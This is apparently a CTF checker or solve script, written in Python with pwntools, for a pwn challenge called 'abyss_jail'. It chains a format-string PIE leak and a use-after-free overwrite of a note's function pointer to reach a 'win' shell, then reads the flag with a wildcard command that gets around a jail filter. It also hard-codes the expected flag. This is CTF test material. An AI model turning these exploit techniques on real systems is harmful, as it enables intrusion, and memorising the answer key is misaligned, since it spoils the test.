#!/usr/bin/env python3
from pwn import *
import re
import sys

EXPECTED_FLAG = "RAMADHANCTF{b1nsh_k3jeb4k_gr3p_nang1s_sed_nyengir}"
LEAK_INDEX = 84
LEAK_LIST_LEN = 120
LEAK_TO_BASE = 0x1780
NOTE_MAGIC = 0x1337C0DEFEEDBABE

FLAG_RE = re.compile(rb"RAMADHANCTF\{[^}\n]+\}")


def menu(io, choice: int):
    io.recvuntil(b"> ")
    io.sendline(str(choice).encode())


def create(io, idx: int, data: bytes):
    menu(io, 1)
    io.recvuntil(b"index:")
    io.sendline(str(idx).encode())
    io.recvuntil(b"content:")
    io.send(data)


def edit(io, idx: int, data: bytes):
    menu(io, 2)
    io.recvuntil(b"index:")
    io.sendline(str(idx).encode())
    io.recvuntil(b"new content:")
    io.send(data)


def delete(io, idx: int):
    menu(io, 3)
    io.recvuntil(b"index:")
    io.sendline(str(idx).encode())


def show(io, idx: int):
    menu(io, 4)
    io.recvuntil(b"index:")
    io.sendline(str(idx).encode())


def run_check(host: str, port: int) -> bool:
    elf = ELF("/root/abyss_jail_probset/challenge/dist/abyss_jail", checksec=False)
    io = remote(host, port, timeout=5)

    try:
        io.recvuntil(b"nickname:")
        io.sendline(b".".join([b"%p"] * LEAK_LIST_LEN))

        data = io.recvuntil(b"1. new", timeout=5)
        if b"hello," not in data:
            return False

        tail = data.split(b"hello,", 1)[1]
        leak_line = None
        for line in tail.splitlines():
            s = line.strip()
            if s and b"0x" in s:
                leak_line = s
                break
        if leak_line is None:
            return False

        leaks = leak_line.split(b".")
        leak = int(leaks[LEAK_INDEX - 1], 16)
        pie = leak - LEAK_TO_BASE
        win = pie + elf.symbols["win"]

        create(io, 0, b"A\n")
        delete(io, 0)
        payload = b"X" * 0x40 + p64(win) + p64(NOTE_MAGIC) + b"\n"
        edit(io, 0, payload)
        show(io, 0)

        io.recvuntil(b"jail$ ", timeout=3)
        io.sendline(b'echo "$(<fla?.tx?)"')
        out = io.recvuntil(b"jail$ ", timeout=3)

        m = FLAG_RE.search(out)
        if not m:
            return False
        return m.group(0).decode() == EXPECTED_FLAG
    finally:
        io.close()


def main():
    if len(sys.argv) != 3:
        print(f"usage: {sys.argv[0]} HOST PORT")
        sys.exit(2)

    host = sys.argv[1]
    port = int(sys.argv[2])

    ok = run_check(host, port)
    if ok:
        print("OK")
        sys.exit(0)

    print("FAIL")
    sys.exit(1)


if __name__ == "__main__":
    main()
